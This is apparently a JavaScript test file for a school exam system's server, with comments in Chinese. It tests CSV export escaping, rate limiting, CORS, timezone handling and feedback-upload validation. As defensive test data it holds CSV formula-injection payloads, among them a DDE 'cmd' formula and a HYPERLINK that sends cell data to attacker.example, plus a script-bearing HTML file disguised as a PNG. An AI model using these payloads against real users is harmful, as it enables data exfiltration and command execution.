/**
 * 這一組守的是幾個「壞掉也不會有人發現」的設定與輸出問題：
 *
 *   1. CSV 匯出的公式注入 —— 學生的姓名／學校是自己填的，若原樣寫進 CSV，
 *      老師用 Excel 打開就可能執行一條公式。
 *   2. 限流的計數單位 —— 要算在「人」頭上，不能算在 IP 上，
 *      否則一整班共用學校同一個對外 IP，同時考試就會互相擠爆。
 *   3. trust proxy —— 沒設的話 req.ip 對所有人都一樣，
 *      上面那條限流和教材存取紀錄的來源 IP 都會失準。
 *   4. CORS 的預設值 —— 沒設 FRONTEND_ORIGIN 時不可以反射任何來源。
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import path from 'path';
import { createRequire } from 'module';
import { fileURLToPath } from 'url';
import fs from 'fs';

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const req = createRequire(path.join(ROOT, 'server', 'package.json'));
const express = req('express');
const ExcelJS = req('exceljs');
process.env.JWT_SECRET ||= 'test-secret-not-used-for-anything-real';

const { csvCell, csvRow } = await import(path.join(ROOT, 'server/src/csv.js'));
const { setPoolForTests } = await import(path.join(ROOT, 'server/src/db.js'));

// ---------------------------------------------------------------- CSV 公式注入

test('CSV：以公式字元開頭的值會被擋成純文字', () => {
  for (const evil of ['=1+1', '+1+1', '-1+1', '@SUM(A1)', '\tfoo', '\rfoo',
                      '=HYPERLINK("http://x/?d="&A1,"點我")', '=cmd|\'/c calc\'!A1']) {
    const cell = csvCell(evil);
    const inner = cell.replace(/^"|"$/g, '');
    assert.ok(!/^[=+\-@\t\r]/.test(inner),
      `「${evil}」處理後仍以公式字元開頭：${cell}`);
  }
});

test('CSV：正常的姓名、校名、數字不會被動到', () => {
  for (const ok of ['王小明', '陳-怡君', '興安國中', '七年一班', 'a@x.com', '100', '0', '80.5']) {
    assert.equal(csvCell(ok), ok, `「${ok}」不應該被改寫`);
  }
  // 只有「開頭」是公式字元才處理；夾在中間的減號、@ 不算
  assert.equal(csvCell('李大 = 小明'), '李大 = 小明');
});

test('CSV：引號與逗號照樣要正確跳脫', () => {
  assert.equal(csvCell('a,b'), '"a,b"');
  assert.equal(csvCell('say "hi"'), '"say ""hi"""');
  assert.equal(csvCell(null), '');
  assert.equal(csvCell(undefined), '');
  assert.equal(csvRow(['a,b', '=1', 'c']), '"a,b",\'=1,c');
});

test('CSV：成績匯出整條路徑擋得住（跑真的路由）', async () => {
  const evil = '=HYPERLINK("http://attacker.example/?d="&A1,"點我")';
  setPoolForTests({ query: async () => [[{
    id: '1', user_id: '1', name: evil, school: '@cmd', class_name: '七年一班',
    email: 'a@x.com', lang: 'python', chapter: null, total_questions: 25,
    correct_count: 20, score: 80, duration_sec: 600,
    submitted_at: new Date('2026-12-03T06:06:00Z'),
  }]] });
  process.env.ADMIN_EMAILS = 't@x.com';
  const adminRoutes = (await import(path.join(ROOT, 'server/src/routes/admin.js'))).default;
  const app = express();
  app.use((r, _s, n) => { r.user = { id: '1', email: 't@x.com', role: 'admin' }; n(); });
  app.use('/api/admin', adminRoutes);
  const srv = app.listen(0);
  try {
    const port = srv.address().port;
    // 用原始位元組看 BOM：fetch 的 .text() 會依編碼規格把開頭的 BOM 吃掉，
    // 檢查解碼後的字串會誤判成「沒有 BOM」。
    const raw = Buffer.from(await fetch(`http://127.0.0.1:${port}/api/admin/scores.csv`)
      .then(r => r.arrayBuffer()));
    assert.deepEqual([...raw.subarray(0, 3)], [0xEF, 0xBB, 0xBF],
      'CSV 開頭要有 UTF-8 BOM，否則 Excel 看中文是亂碼');
    const csv = raw.toString('utf8').replace(/^\uFEFF/, '');
    for (const line of csv.split('\r\n').slice(1).filter(Boolean)) {
      for (const cell of line.split(',')) {
        assert.ok(!/^[=+\-@\t\r]/.test(cell.replace(/^"|"$/g, '')),
          `這一格 Excel 會當公式執行：${cell}`);
      }
    }
  } finally { srv.close(); }
});

// ------------------------------------------------------- 伺服器設定（讀原始碼確認）

// 伺服器的組裝在 app.js，index.js 只負責跑遷移與 listen（拆開是為了讓
// 測試與模擬可以直接 import app 自己挑 port）。這些設定要去 app.js 找。
const indexSrc = fs.readFileSync(path.join(ROOT, 'server/src/app.js'), 'utf8');

test('設定：有開 trust proxy，req.ip 才會是學生真正的 IP', () => {
  assert.match(indexSrc, /app\.set\(\s*['"]trust proxy['"]\s*,\s*1\s*\)/,
    'Render 在前面有一層代理，沒設 trust proxy 的話 req.ip 對所有人都一樣');
});

test('設定：限流算在「人」頭上，不是算在 IP 上', () => {
  assert.match(indexSrc, /const byUser\s*=\s*req\s*=>\s*\(?\s*req\.user/,
    '要有 byUser 這個以使用者為單位的計數 key');
  assert.match(indexSrc, /key\s*=\s*byUser/, 'rateLimit 的預設 key 應該是 byUser');
  // 考試與後台不可以寫死用 IP
  for (const route of ['/api/exam', '/api/admin']) {
    const line = indexSrc.split('\n').find(l => l.includes(`app.use('${route}'`));
    assert.ok(line, `找不到 ${route} 的掛載`);
    assert.ok(!/key:\s*req\s*=>\s*['"]?ip/.test(line),
      `${route} 不該用 IP 當限流單位：一整班共用一個學校 IP`);
  }
});

test('設定：/api/auth 的額度容得下一整班同時登入', () => {
  const line = indexSrc.split('\n').find(l => l.includes("app.use('/api/auth'"));
  const max = Number(/max:\s*(\d+)/.exec(line)?.[1]);
  assert.ok(max >= 120, `登入限流 max=${max}，四十人的班級每人約 3 個請求就會塞爆`);
});

test('設定：沒設 FRONTEND_ORIGIN 時不可以反射任何來源', () => {
  assert.doesNotMatch(indexSrc, /origin:\s*process\.env\.FRONTEND_ORIGIN\s*\|\|\s*true/,
    '`|| true` 等於放行任何網站帶著使用者 cookie 來讀 API');
  assert.match(indexSrc, /if\s*\(\s*FRONTEND_ORIGIN\s*\)/,
    '應該改成「有設才開 CORS，沒設就只允許同源」');
});

test('設定：會戳資料庫的 /api/health/deep 有限流', () => {
  const line = indexSrc.split('\n').find(l => l.includes("'/api/health/deep'"));
  assert.match(line, /rateLimit\(/, '這條路沒有限流的話，任何人都能一直戳資料庫');
});

// -------------------------------------------------------------- 老師出考卷的代碼

test('出考卷：存不進資料庫時不可以還給一組假的代碼', async () => {
  // 代碼會直接印在考卷上，老師日後靠它補印。存檔失敗卻照樣回代碼的話，
  // 那張卷早就發下去了，事後才發現調不回來。
  setPoolForTests({ query: async (sql) => {
    if (/INSERT INTO papers/.test(sql)) throw Object.assign(new Error('連線逾時'), { code: 'ETIMEDOUT' });
    return [[]];
  } });
  process.env.ADMIN_EMAILS = 't@x.com';
  const adminRoutes = (await import(path.join(ROOT, 'server/src/routes/admin.js'))).default;
  const app = express();
  app.use((r, _s, n) => { r.user = { id: '1', email: 't@x.com', role: 'admin' }; n(); });
  app.use('/api/admin', adminRoutes);
  const srv = app.listen(0);
  try {
    const port = srv.address().port;
    const r = await fetch(`http://127.0.0.1:${port}/api/admin/paper?lang=cpp&count=5&mode=real`)
      .then(x => x.json());
    assert.ok(Array.isArray(r.qs) && r.qs.length === 5, '題目還是要正常出得來');
    assert.equal(r.code, null, '存檔失敗時 code 必須是 null，不能給一組調不回來的代碼');
  } finally { srv.close(); }
});

test('出考卷：代碼撞號會換一組重試，不會整個失敗', async () => {
  let tries = 0;
  setPoolForTests({ query: async (sql) => {
    if (/INSERT INTO papers/.test(sql)) {
      tries++;
      if (tries === 1) throw Object.assign(new Error('dup'), { code: 'ER_DUP_ENTRY' });
      return [{ affectedRows: 1 }];
    }
    return [[]];
  } });
  process.env.ADMIN_EMAILS = 't@x.com';
  const adminRoutes = (await import(path.join(ROOT, 'server/src/routes/admin.js'))).default;
  const app = express();
  app.use((r, _s, n) => { r.user = { id: '1', email: 't@x.com', role: 'admin' }; n(); });
  app.use('/api/admin', adminRoutes);
  const srv = app.listen(0);
  try {
    const port = srv.address().port;
    const r = await fetch(`http://127.0.0.1:${port}/api/admin/paper?lang=cpp&count=5&mode=real`)
      .then(x => x.json());
    assert.equal(tries, 2, '撞號後應該換一組代碼再試一次');
    assert.match(String(r.code), /^[23456789A-HJ-NP-Z]{6}$/, '重試成功後要給得出代碼');
  } finally { srv.close(); }
});

// ------------------------------------------------------------------ 匯出的時區

const { localStamp, excelDate } = await import(path.join(ROOT, 'server/src/localtime.js'));

test('時區：CSV 的時間是台灣當地時間，不是 UTC', () => {
  // 2026-12-03T06:06:19Z 就是台灣時間 14:06:19
  assert.equal(localStamp(new Date('2026-12-03T06:06:19Z')), '2026-12-03 14:06:19');
});

test('時區：靠近午夜時日期也要對（原本會差一天）', () => {
  // 台灣 12/3 早上 7:30 的考試，UTC 是 12/2 23:30。
  // 用 UTC 匯出的話，老師想看「12/3 誰考過」會整批抓錯。
  assert.equal(localStamp(new Date('2026-12-02T23:30:00Z')), '2026-12-03 07:30:00');
  // 另一邊：台灣 12/3 凌晨 0:05
  assert.equal(localStamp(new Date('2026-12-02T16:05:00Z')), '2026-12-03 00:05:00');
});

test('時區：Excel 的日期格會平移成當地鐘面', () => {
  // Excel 的日期格沒有時區，存的是鐘面序列值；ExcelJS 由 JS Date 的 UTC
  // 時刻換算序列（本次已由解開 xlsx 讀原始序列值確認）。所以要讓 Excel
  // 顯示台灣時間，送進去的 Date 其 UTC 鐘面就必須等於台灣鐘面。
  const shifted = excelDate(new Date('2026-12-03T06:06:19Z'));
  assert.equal(shifted.toISOString(), '2026-12-03T14:06:19.000Z');
  assert.equal(excelDate(null), null);
  assert.equal(excelDate('不是日期'), null);
});

test('時區：匯出整條路徑都用當地時間（跑真的路由）', async () => {
  const when = new Date('2026-12-02T23:30:00Z');       // 台灣 12/3 早上 7:30
  setPoolForTests({ query: async () => [[{
    id: '1', user_id: '1', name: '王小明', school: '興安國中', class_name: '七年一班',
    email: 'a@x.com', lang: 'cpp', chapter: '3', total_questions: 25,
    correct_count: 20, score: 80, duration_sec: 600, submitted_at: when,
  }]] });
  process.env.ADMIN_EMAILS = 't@x.com';
  const adminRoutes = (await import(path.join(ROOT, 'server/src/routes/admin.js'))).default;
  const app = express();
  app.use((r, _s, n) => { r.user = { id: '1', email: 't@x.com', role: 'admin' }; n(); });
  app.use('/api/admin', adminRoutes);
  const srv = app.listen(0);
  try {
    const port = srv.address().port;

    const csv = await fetch(`http://127.0.0.1:${port}/api/admin/scores.csv`).then(r => r.text());
    assert.match(csv, /2026-12-03 07:30:00/, 'CSV 應該寫台灣時間 12/3 07:30');
    assert.doesNotMatch(csv, /2026-12-02T23:30/, 'CSV 不該再出現 UTC 的 12/2 23:30');

    const res = await fetch(`http://127.0.0.1:${port}/api/admin/scores.xlsx`);
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load(Buffer.from(await res.arrayBuffer()));
    const cell = wb.getWorksheet('成績明細').getRow(2).getCell(11);
    assert.equal(cell.type, ExcelJS.ValueType.Date, '繳交時間要是真正的日期格，老師才能在 Excel 裡排序');
    assert.equal(cell.value.toISOString(), '2026-12-03T07:30:00.000Z',
      'Excel 鐘面應該是台灣時間 12/3 07:30');
    // 檔名也要用當地日期
    assert.match(res.headers.get('content-disposition'), /scores-2026-12-\d\d\.xlsx/);
  } finally { srv.close(); }
});

// ---------------------------------------------------------------- 題型總覽

const { classify, distribution, QTYPES } = await import(path.join(ROOT, 'server/src/qtypes.js'));

test('題型：分類規則不重疊得太離譜，大部分題目歸得了類', async () => {
  const { qbank2100 } = await import(path.join(ROOT, 'server/src/qbank.js'));
  const bank = qbank2100();
  const other = bank.filter(q => classify(q) === 'other').length;
  const pct = other / bank.length;
  // 這是比對關鍵字的估計值，不要求完美，但「其他」過半就失去概覽的意義
  assert.ok(pct < 0.2, `歸不了類的題目佔 ${(pct * 100).toFixed(1)}%，分類規則需要補`);
  // 每一種宣告的題型都要真的抓得到題目，否則就是死規則
  const hit = new Set(bank.map(classify));
  const dead = QTYPES.filter(t => !hit.has(t.id)).map(t => t.name);
  assert.deepEqual(dead, [], `這些題型一題都沒抓到：${dead.join('、')}`);
});

test('題型：排序在前的規則優先，「執行幾次」不會被當成「問輸出」', () => {
  assert.equal(classify({ q: '下列程式中 i = i*3 共執行幾次？' }), 'count');
  assert.equal(classify({ q: '下列程式輸出為何？' }), 'output');
  assert.equal(classify({ q: '7×8 二維陣列每元素 2 bytes，A[0][0] = 280，求 A[3][5] 位址？' }), 'addr');
  assert.equal(classify({ q: '氣泡排序的時間複雜度（最壞）？' }), 'big_o');
  assert.equal(classify({ q: '下列程式執行後 sum 的值？' }), 'value');
});

test('題型：distribution 的百分比加起來接近 100', () => {
  const qs = [{ q: '輸出為何？' }, { q: '執行幾次？' }, { q: 'sum 的值？' }, { q: '這是什麼東西' }];
  const d = distribution(qs);
  const sum = d.reduce((a, t) => a + t.pct, 0);
  assert.ok(Math.abs(sum - 100) < 1.5, `百分比加總 ${sum}，偏離 100 太多`);
  assert.equal(d.reduce((a, t) => a + t.count, 0), qs.length, '題數加總對不上');
});

test('題型總覽：端點回得出完整結構（跑真的路由）', async () => {
  setPoolForTests({ query: async () => [[]] });
  process.env.ADMIN_EMAILS = 't@x.com';
  const adminRoutes = (await import(path.join(ROOT, 'server/src/routes/admin.js'))).default;
  const app = express();
  app.use((r, _s, n) => { r.user = { id: '1', email: 't@x.com', role: 'admin' }; n(); });
  app.use('/api/admin', adminRoutes);
  const srv = app.listen(0);
  try {
    const d = await fetch(`http://127.0.0.1:${srv.address().port}/api/admin/qtypes`).then(r => r.json());
    assert.ok(d.題庫總數 > 2000, `題庫總數看起來不對：${d.題庫總數}`);
    assert.ok(Array.isArray(d.題庫分布) && d.題庫分布.length >= 8, '題庫分布太少');
    assert.ok(Object.keys(d.各章節).length >= 7, '章節數不足');
    assert.ok(d.實際出卷.樣本數 >= 100, '實際出卷的樣本太小');
    // 這是整件事的重點：學生的卷裡真的要有人工題庫的題目
    assert.ok(d.實際出卷.人工題庫佔比 > 20,
      `學生抽到的人工題庫只有 ${d.實際出卷.人工題庫佔比}%，混合沒有生效`);
  } finally { srv.close(); }
});

// ------------------------------------------------------------ 學生意見回饋

/** 一張真的 1×1 PNG */
const TINY_PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJ' +
  'AAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';

async function feedbackServer() {
  const saved = [];
  setPoolForTests({ query: async (sql, p) => {
    if (/INSERT INTO feedback/.test(sql)) { saved.push(p); return [{ insertId: 1 }]; }
    return [[]];
  } });
  const routes = (await import(path.join(ROOT, 'server/src/routes/feedback.js'))).default;
  const app = express();
  app.use(express.json({ limit: '1mb' }));
  app.use((r, _s, n) => { r.user = { id: '1', email: 's@x.com', role: 'student', approval_status: 'approved' }; n(); });
  app.use('/api/feedback', routes);
  const srv = app.listen(0);
  const post = body => fetch(`http://127.0.0.1:${srv.address().port}/api/feedback`, {
    method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body),
  }).then(async r => ({ status: r.status, body: await r.json() }));
  return { srv, post, saved };
}

test('意見回饋：文字與截圖都收得下', async () => {
  const { srv, post, saved } = await feedbackServer();
  try {
    assert.equal((await post({ kind: 'bug', message: '按下一題沒有反應' })).status, 200);
    assert.equal((await post({ kind: 'bug', message: '畫面破掉了', shot: TINY_PNG })).status, 200);
    assert.equal(saved.length, 2);
    assert.equal(saved[1][5], 'image/png', '存進去的圖片型別不對');
    assert.ok(Buffer.isBuffer(saved[1][6]) && saved[1][6].length > 0, '圖片沒有存成 Buffer');
  } finally { srv.close(); }
});

test('意見回饋：宣告是圖片、內容其實是 HTML 的檔案要擋下來', async () => {
  // 只看前端宣告的 MIME 是不夠的，那是可以亂填的。若放進來又原樣送回瀏覽器，
  // 等於在自己的網域上託管別人寫的一頁。所以要用檔頭位元組判斷。
  const { srv, post, saved } = await feedbackServer();
  try {
    const evil = 'data:image/png;base64,' +
      Buffer.from('<html><script>alert(document.cookie)</script></html>').toString('base64');
    const r = await post({ kind: 'bug', message: '這是一個偽裝成圖片的檔案', shot: evil });
    assert.equal(r.status, 400, '假圖片被收下了');
    assert.equal(saved.length, 0, '假圖片竟然寫進資料庫');
  } finally { srv.close(); }
});

test('意見回饋：太大的圖、外部網址、空訊息都要擋', async () => {
  const { srv, post, saved } = await feedbackServer();
  try {
    assert.equal((await post({ kind: 'bug', message: '圖片過大的測試',
      shot: 'data:image/png;base64,' + Buffer.alloc(500 * 1024).toString('base64') })).status, 400, '超過上限的圖被收下了');
    assert.equal((await post({ kind: 'bug', message: '外部網址的測試',
      shot: 'https://evil.example/x.png' })).status, 400, '外部網址被當成截圖收下了');
    assert.equal((await post({ kind: 'bug', message: '壞' })).status, 400, '太短的訊息被收下了');
    assert.equal((await post({ kind: 'bug', message: '   ' })).status, 400, '空白訊息被收下了');
    assert.equal(saved.length, 0);
  } finally { srv.close(); }
});

test('意見回饋：分類與長度會被收斂，不信任前端送的值', async () => {
  const { srv, post, saved } = await feedbackServer();
  try {
    await post({ kind: '<script>', message: '分類亂填的測試' });
    assert.equal(saved[0][1], 'other', '未知的分類應該收斂成 other');
    await post({ kind: 'bug', message: 'x'.repeat(5000), page: 'y'.repeat(300) });
    assert.ok(saved[1][2].length <= 2000, `訊息沒有截斷，長度 ${saved[1][2].length}`);
    assert.ok((saved[1][3] || '').length <= 64, '頁面欄位沒有截斷');
  } finally { srv.close(); }
});

// ------------------------------------------- 資料庫連不上 ≠ 沒登入

test('冷啟動：資料庫連不上時回 503，不要把已登入的人當成沒登入', async () => {
  /* TiDB 與 Render 的免費方案都會休眠，一早第一個人很容易遇到。
     以前這種情況會回 401，學生被丟回登入畫面——他明明登入著，
     再點一次 Google 登入也一樣失敗（那也要資料庫），卡死又沒有說明。 */
  const jwtLib = req('jsonwebtoken');
  process.env.JWT_SECRET ||= 'test-secret-not-used-for-anything-real';
  setPoolForTests({ query: async (sql) => {
    if (/^(CREATE|ALTER|SELECT COLUMN_NAME)/i.test(String(sql).trim())) return [[]];
    throw Object.assign(new Error('connect ETIMEDOUT'), { code: 'ETIMEDOUT' });
  } });
  const app = (await import(path.join(ROOT, 'server/src/app.js'))).default;
  const srv = app.listen(0);
  try {
    const base = `http://127.0.0.1:${srv.address().port}`;
    const good = jwtLib.sign({ uid: '1', email: 's@x.com', role: 'student' }, process.env.JWT_SECRET, { expiresIn: 3600 });

    for (const p of ['/api/auth/me', '/api/exam/mine']) {
      const r = await fetch(base + p, { headers: { Cookie: 'session=' + good } });
      assert.equal(r.status, 503, `${p} 在資料庫連不上時應該回 503，回了 ${r.status}`);
      const b = await r.json();
      assert.match(b.error, /稍候|喚醒/, `${p} 的訊息要讓人知道稍後再試：${b.error}`);
    }

    // 真的沒登入，或 token 壞掉，仍然要是 401——不能全部變成 503
    const noCookie = await fetch(base + '/api/auth/me');
    assert.equal(noCookie.status, 401, '沒有 cookie 應該是 401');
    const bad = await fetch(base + '/api/auth/me', { headers: { Cookie: 'session=not-a-valid-token' } });
    assert.equal(bad.status, 401, 'token 無效應該是 401，不是 503');
  } finally { srv.close(); }
});
